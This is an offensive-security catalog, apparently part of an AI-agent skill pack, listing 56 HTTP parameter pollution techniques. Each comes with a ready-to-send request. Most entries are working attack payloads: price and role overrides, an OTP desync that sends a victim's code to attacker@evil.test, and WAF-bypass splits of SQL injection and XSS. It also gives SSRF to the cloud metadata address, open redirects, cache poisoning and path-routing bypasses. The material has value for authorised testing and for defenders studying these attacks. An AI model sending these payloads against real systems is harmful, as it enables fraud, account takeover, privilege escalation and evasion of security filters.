# HPP Technique Catalog (56)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete request
and when to use it. Grouped §A–§G. Foundation is OWASP WSTG + the Carettoni/di Paola and
Balduzzi research; advanced entries draw on HackTricks, PayloadsAllTheThings, Claroty/Team82
WAF-bypass work, and real bounty writeups. Replace destructive/overriding values with
scoped read-only PoCs on your own test accounts in client work. Legend: `‹…›` placeholder
· `▸` technique · `⚑` gotcha · `★` high-signal.

> **Count check:** §A 10 · §B 10 · §C 8 · §D 9 · §E 6 · §F 8 · §G 5 = **56** distinct
> techniques. Pick by parser (`02`) and goal (`04` server-side, `05` client-side).

---

## §A — Detection & parser fingerprinting

**▸ A1. Differential marker probe ★.** The one request that classifies the stack: two
distinct markers, read the raw output.
```
?p=AAAA&p=BBBB      →  AAAA=first · BBBB=last · AAAA,BBBB=concat · both=array
```

**▸ A2. First-wins confirmation.** Prove occurrence #1 is authoritative (Tomcat/JSP,
Flask, Go `.Get`, Perl, mod_wsgi, IBM HTTP Server).
```
?id=‹legit›&id=‹probe›     (response/behaviour tracks the legit first value)
```

**▸ A3. Last-wins confirmation.** Prove occurrence #2 wins (PHP/Apache, Django, Tornado,
Rails, Lotus Domino) — the most useful for *override* attacks.
```
?id=‹legit›&id=‹probe›     (response tracks the probe / last value)
```

**▸ A4. Concat fingerprint (ASP.NET/IIS, Node).** A comma-joined echo reveals a stack
where you can smuggle syntax through the join (`§D1`).
```
?q=red&q=blue              →  server treats q as "red,blue"
```

**▸ A5. Array/list fingerprint.** Both values usable independently → Go `Query()[]`,
Python/Zope, or a bracket reader.
```
?q=a&q=b     ?q[]=a&q[]=b   (watch for list semantics / type change)
```

**▸ A6. Encoded-ampersand reflection probe ★.** The client-side HPP detector: inject a
URL-encoded `&` + marker and look for a *decoded* extra param in generated links.
```
?poll=123%26hpptest=1       →  look for href/src/action="...?poll=123&hpptest=1"
```

**▸ A7. `name[]` precedence probe.** Does the app prefer `name` or `name[]`, and does
sending the array form change the type / code path (Spring prefers plain `name`)?
```
?role=user&role[]=admin     ?role[]=admin&role=user
```

**▸ A8. Null-byte / name-mangling probe (PHP).** PHP truncates the param name at `%00`
and maps `.`/space/`[` to `_` — fingerprints PHP and dodges exact-name filters.
```
?token%00ignored=x          ?user.name=x   (PHP → user_name)
```

**▸ A9. Separator probe (`;`).** Ruby WEBrick / legacy CGI split the query on `;`; most
stacks don't. Distinguishes stacks and finds proxy/app separator desync.
```
?a=1;a=2       ?a=1;b=2      (if b appears, ';' is a separator here)
```

**▸ A10. Case-collision probe.** `?ID=1&id=2` — one merged value (case-insensitive
binder, ASP/.NET) vs two distinct params (most others). Fingerprint + a filter dodge.
```
?Id=1&iD=2&ID=3&id=4
```

---

## §B — Server-side override & validation/business desync

Full exploitation in `04-server-side-hpp.md`. These are the catalog entries.

**▸ B1. Last-wins override of a server-fixed param ★.** Append your copy after the app's
on a last-wins stack (PHP/Django/Rails) to overwrite price/role/qty/recipient.
```
POST /cart/add        item=42&price=100.00&price=0.01     (app booked 0.01)
```

**▸ B2. First-wins override (prepend).** On a first-wins stack (Tomcat/Flask/Go) your
copy must come *first* to win.
```
POST /transfer        amount=1&amount=10000               (first wins → 1)
```

**▸ B3. Validation-vs-business-layer desync ★.** Validator reads occurrence A and
approves; business logic reads occurrence B. Needs no two frameworks — just two read
APIs (`getParameter` vs `getParameterValues[1]`), see `02 §B`.
```
?user=victim&user=attacker   (ACL check passes on "victim", action runs as/for the other)
```

**▸ B4. Override a hidden / injected server param.** A value the app adds server-side
(or hides in a form) is re-read from the request and your duplicate wins.
```
POST /profile  email=me@test&role=user&role=admin         (role was a hidden field)
```

**▸ B5. Role / privilege override.** Specifically target authorization fields
(`role`, `isAdmin`, `grant`, `scope`, `plan`, `tier`).
```
?action=upgrade&tier=free&tier=enterprise
```

**▸ B6. Price / quantity / amount tampering.** Classic logic abuse; the OWASP funds-
transfer pattern.
```
/send?from=A&to=B&amount=10000&from=C      qty=1&qty=-1      price=99&price=0
```

**▸ B7. Append an unexpected recipient/target.** Add a second `from`/`to`/`account`/
`id` the app didn't expect; last-or-first-wins reroutes the action.
```
/send?from=victim&to=attacker&amount=10&to=attacker2
```

**▸ B8. OTP / token generation-vs-delivery desync ★.** App generates the secret against
one occurrence but *delivers* it against another — receive a victim's OTP.
```
POST /otp  email=victim@corp.com&email=attacker@evil.test
           (OTP computed for victim, mailed to attacker, or vice-versa)
```

**▸ B9. Account/identifier override in a 2-step flow.** Set the identifier benignly in
step 1 (passes ownership check), duplicate it so step 2 acts on another.
```
/reset?account=me&account=victim           (reset token issued for victim)
```

**▸ B10. Cross-transport override (query + body) ★.** Same name in URL and body; the
merge precedence (PHP `request_order`/`GPC`, Express query+body, Spring) picks a winner
*different* from two same-location copies.
```
POST /api?role=user      body: role=admin                 (body wins → privilege)
```

---

## §C — Client-side HPP (link / form / redirect pollution)

Full exploitation in `05-client-side-hpp.md`.

**▸ C1. Encoded-`&` into a generated link ★.** Reflected param written into an `<a href>`
without re-encoding `&`; the extra param rides the victim's click.
```
/share?id=5%26action=delete   →  <a href="/share?id=5&action=delete">
```

**▸ C2. Pollute a redirect / `return_to` param.** Inject a second `url`/`next`/`redirect`
so the server-built redirect carries attacker destination (chain → open redirect).
```
?lang=en%26next=https://evil.test   →  Location: /set?lang=en&next=https://evil.test
```

**▸ C3. Inject a param into a generated `<form action>`.** The form the server emits
gains an attacker field/target; victim's submit sends it.
```
?ref=abc%26action=transfer%26to=attacker
```

**▸ C4. DOM-based HPP ★.** Client JS builds a URL/`fetch` from `location.search`/`hash`
and concatenates attacker params without encoding `&`.
```
#filter=x%26admin=1    →  JS: fetch('/api?filter='+val)  → /api?filter=x&admin=1
```

**▸ C5. Pollute pagination / sort / filter links.** The server rebuilds "next page"
links from your params; inject an extra one that persists across navigation.
```
?page=2%26role=admin   →  "Next" link = ?page=3&role=admin (if naively rebuilt)
```

**▸ C6. Poison a share / invite / tracking link.** Server generates a shareable URL
embedding your reflected param; the decoded `&` adds a parameter for every recipient.
```
?campaign=x%26coupon=FREE100
```

**▸ C7. Follow-on request pollution (two-hop).** Server emits a link/redirect to a
*second* endpoint; your extra param only matters there.
```
/go?dest=profile%26tab=admin   →  redirect to /profile?tab=admin
```

**▸ C8. Query→fragment / path break-out.** Use `%23` (`#`) or path chars to push the
emitted URL into a fragment or new segment the client router reads.
```
?q=hello%23/admin      ?q=x%26redirect=//evil.test
```

---

## §D — WAF / filter bypass by splitting

Full detail in `04-server-side-hpp.md`. Split a blocked payload so the WAF sees fragments
while the app reassembles it — exploits the edge-vs-backend gap (`02 §E`).

**▸ D1. Concat-join smuggling (ASP.NET/IIS) ★.** The stack joins duplicates with a comma;
use that comma as *syntax*. Classic SQLi split:
```
?id=1/**/UNION/*&id=*/SELECT/*&id=*/1,2,3--     → app sees: 1/**/UNION/*,*/SELECT/*,*/1,2,3--
```
Each fragment alone looks benign to the WAF; the comma-join reconstructs the statement.

**▸ D2. Split a blocked keyword across duplicates.** First-wins/last-wins stacks: put the
payload fully in the authoritative occurrence, a decoy in the other, so a signature keyed
on the full string in the "wrong" slot misses.
```
?q=UNION+SELECT+pass+FROM+users&q=hello     (PHP last-wins reads #1? no — put payload last)
```
⚑ Direction matters: payload goes in the occurrence the **app** keeps, decoy where the
**WAF** looks. Confirm with `A1` first.

**▸ D3. Split an XSS payload across duplicates (concat stacks).**
```
?x=<img/src/&x=onerror=alert(1)>            (ASP.NET join → <img/src/,onerror=alert(1)>)
?x=<svg&x=onload=alert(1)>
```

**▸ D4. Query-vs-body split (query-only WAF) ★.** Edge inspects the query string; put the
real payload in the body copy that the app merges/prefers.
```
GET  /search?q=benign        +        POST body: q=' OR 1=1-- -
(or same URL, duplicate in body; app's request_order/merge reads the body copy)
```

**▸ D5. Multipart split.** Duplicate `name=` parts; a WAF that doesn't fully parse
multipart misses the second, which the app reads.
```
--b
Content-Disposition: form-data; name="q"

benign
--b
Content-Disposition: form-data; name="q"

' OR 1=1-- -
--b--
```

**▸ D6. JSON duplicate-key split ★.** WAF parses one key, app's JSON lib keeps the other
(most keep **last**: Jackson, `JSON.parse`, Python `json`).
```json
{"q":"benign","q":"' OR 1=1-- -"}
{"role":"user","role":"admin"}
```

**▸ D7. Encoded-`&` to hide the second param.** Edge sees one param with a weird value;
the app (or a downstream decode) splits it into two.
```
?a=1%26b=2       ?a=1%2526b=2   (double-encode when one decode happens in transit)
```

**▸ D8. Param-name mangling to dodge name rules (PHP) ★.** WAF blocks `cmd=`; PHP maps
these to `cmd`.
```
?cmd%00x=id      ?cmd =id   (leading/trailing space)     ? cmd=id
```

**▸ D9. Array-shape change past a signature.** WAF signature expects scalar `a=<payload>`;
send `a[]=<payload>` (or `a[x]=`) so the shape no longer matches while the app still reads
the value.
```
?a[]=' OR 1=1-- -        ?a[0]=' OR 1=1-- -
```

---

## §E — Injection smuggling via the "other" occurrence

HPP as a *delivery vehicle* for another class. Keep occurrence #1 benign to pass
validation/WAF; weaponize the occurrence the sink parses. Payloads/impact live in the
linked skills.

**▸ E1. SQLi in the parsed occurrence ★.** Benign value satisfies the WAF/validator;
SQLi in the occurrence the query builder reads. (`../sqli`)
```
?id=1&id=1 AND (SELECT ...)-- -          (last-wins) ·  reverse order for first-wins
```

**▸ E2. XSS in the reflected occurrence.** The echoed occurrence carries the breakout;
the other is clean for the filter. (`../xss`)
```
?name=John&name="><svg onload=alert(1)>
```

**▸ E3. SSRF via a polluted URL param ★.** Validator checks the allow-listed first `url`;
fetcher uses the second. (`../ssrf`)
```
?url=https://allowed.test&url=http://169.254.169.254/latest/meta-data/
```

**▸ E4. Open redirect via a second destination param.** (`../open-redirect`)
```
?next=/dashboard&next=//evil.test        ?redirect=/ok&redirect=https://evil.test
```

**▸ E5. Path / matrix-parameter injection.** Inject matrix params (`;k=v`) or extra path
segments a router joins; smuggle auth/routing values past a path-based check (`§G3`).
```
/report;id=1;id=2      /files/public;../admin      /api/v1;jsessionid=x/users
```

**▸ E6. Combine with header/host pollution.** Pair param HPP with duplicate
`X-Forwarded-*`/`Host` so the "trusted" and "used" values differ. (`../host-header-attacks`,
`../request-smuggling`)
```
Host: real.test            X-Forwarded-Host: evil.test   +  ?host=real&host=evil
```

---

## §F — Encoding, array, nesting & transport variants

**▸ F1. `%26` encoded ampersand (the core primitive) ★.** Literal `&` in a value
server-side; a real separator once decoded into generated output or on a re-decode.
```
?a=1%26b=2       (one param "1&b=2" here → two params "a=1","b=2" after decode)
```

**▸ F2. Double / triple URL-encoding.** When a layer decodes once in transit, pre-encode
so the `&`/`=` appears only at the final hop.
```
?a=1%2526b=2     (%2526 → %26 → & )
```

**▸ F3. `name[]` array injection.** Force array semantics to change type/path or to add
elements (mass-assignment, prototype pollution). (`../prototype-pollution`)
```
?a[]=1&a[]=2     ?user[role]=admin     ?a[__proto__][x]=1
```

**▸ F4. Nested-key injection.** Bracketed sub-keys build nested objects (Rails/Express/
PHP) — reach fields the flat form hid.
```
?user[isAdmin]=true     ?order[items][0][price]=0.01
```

**▸ F5. Mixed `name` + `name[]`.** Send both forms; stacks that prefer one (Spring plain
`name`) vs coerce can be steered or crashed.
```
?role=user&role[]=admin&role[]=root
```

**▸ F6. Semicolon-separated params.** On stacks/proxies that split on `;`, smuggle a param
past a `&`-only filter.
```
?a=1;b=2;a=3
```

**▸ F7. Query + body duplicate (merge precedence) ★.** Same name in two transports; the
framework merge order decides. Also a WAF-scope bypass (`§D4`).
```
POST /x?role=user        body: role=admin
```

**▸ F8. Multipart duplicate parts.** Two parts, same `name`; parser keeps first/last and
WAFs under-inspect multipart (`§D5`). Also combine with a filename HPP for upload bugs
(`../file-upload`).
```
name="q" (benign) ... name="q" (payload)
```

---

## §G — Infrastructure desync (proxy / cache / routing)

**▸ G1. Proxy-vs-backend parser disagreement ★.** The CDN/reverse-proxy/WAF keeps a
different occurrence than the origin — the root of most WAF bypasses (`02 §E`). Map both,
then place payload where the origin reads and decoy where the proxy reads.
```
?p=benign&p=PAYLOAD   vs   ?p=PAYLOAD&p=benign   (binary-search which side keeps which)
```

**▸ G2. Cache-key confusion ★.** A duplicate param is **unkeyed** by the cache but
**reflected/used** by the origin → poison a shared cached response for all users.
(`../web-cache`)
```
?id=1&id=2   (cache keys on first "id=1" copy; origin reflects the second into the body)
```

**▸ G3. Routing / path-matrix confusion.** Front door routes/authorizes on one path or
matrix param; the app resolves another → reach a restricted route.
```
/public;/admin        /app;jsessionid=x/admin        /a/..;/admin
```

**▸ G4. Load-balancer / rule-engine vs app.** An LB routing/ACL rule reads the first
occurrence; the app the last — send one value for the rule, another for the app.
```
?tenant=public&tenant=internal
```

**▸ G5. Rewrite-rule / gateway param injection.** A reverse-proxy rewrite appends/forwards
a param built from your input; inject an extra one that the upstream service trusts.
```
?lang=en%26internal_api_key=‹guess›   →  proxy forwards ...&internal_api_key=... upstream
```

---

## Choosing fast

- **First, fingerprint** (`§A1`) — everything depends on first/last/all/array (`02`).
- **Override a value?** → `§B`, and `04`. Know which occurrence the stack keeps.
- **Beat a WAF/filter?** → `§D` + `§G1`, and `04`. Find the edge-vs-app gap first.
- **Deliver another injection?** → `§E`, and the target class's own skill.
- **Poison a link/redirect/form for a victim?** → `§C`, and `05`. Hunt for `%26`-decode.
- **Cache/route confusion?** → `§G`, and `../web-cache` / `../request-smuggling`.
